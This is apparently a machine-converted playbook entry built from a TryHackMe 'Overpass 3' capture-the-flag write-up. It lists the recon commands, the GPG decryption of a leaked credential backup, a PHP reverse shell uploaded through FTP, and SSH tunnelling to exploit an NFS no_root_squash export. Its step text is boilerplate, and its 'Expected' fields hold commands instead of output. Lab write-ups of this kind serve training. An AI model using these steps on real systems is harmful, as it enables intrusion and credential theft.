---
id: challenge-overpass-3b085b
name: Overpass
description: This is write-up for tryhackme room name overpass3 Difficulty Level - Medium Start with Nmap scan as usual. FTP won't allow anonymous login so we need to enumerate further. Run gobuster In backups directory we can find ZIP file, when unzip the file we able to find GPG encrypt Excel file and key. first need to import the gpg key, then we can decrypt open the file we get some customer details with passwords we have couple of username and password, when we try to those credential for SSH login it fail, but FTP login for Paradox user works. The backups directory look similar to what we saw in brow
category: crypto
triggers: [overpass, general, unknown]
tools: [nmap, gobuster, file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: munazzir-tryhackme-writeup-1810d16ccc32
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Overpass

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `munazzir-tryhackme-writeup-1810d16ccc32.json` (`TECH-D7F12287E628DCEE`)
**Source validation:** `imported`

## When to use

- Overpass
- general
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -A -oN initial $IP
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** $ gpg --import priv.key $ gpg CustomerDetails.xlsx.gpg

### 3. Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** http://$IP/backups/../php-reverse-shell.php

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: #no root squash for NFS /home/james *(rw,fsid=0,sync,no_root_squash,insecure) #ssh public key id_rsa.pub #local listen open port program vers proto port service 100000 4 tcp 111 portmapper 100000 3 tcp 111 portmapper 100000 2 tcp 111 portmapper 100000 4 udp 111 portmapper 100000 3 udp 111 portmapper 100000 2 udp 111 portmapper 100005 1 udp 20048 mountd 100005 1 tcp 20048 mountd 100005 2 udp 20048 mountd 100005 2 tcp 20048 mountd 100005 3 udp 20048 mountd 100005 3 tcp 20048 mountd 100024 1 udp 42167 status 100024 1 tcp 34731 status 100003 3 tcp 2049 nfs 100003 4 tcp 2049 nfs 100227 3 tcp 2049 nfs_acl 100021 1 udp 41637 nlockmgr 100021 3 udp 41637 nlockmgr 100021 4 udp 41637 nlockmgr 100021 1 tcp 33285 nlockmgr 100021 3 tcp 33285 nlockmgr 100021 4 tcp 33285 nlockmgr

### 5. Documented command 5

Run the documented command 5 and inspect its output.

```bash
sudo ssh -L 111:127.0.0.1:111 -L 2049:127.0.0.1:2049 -L 20048:127.0.0.1:20048 -i id_rsa paradox@IP
```

### 6. Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** sudo mount -t nfs -o nolock localhost:/home/james /tmp/mount

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
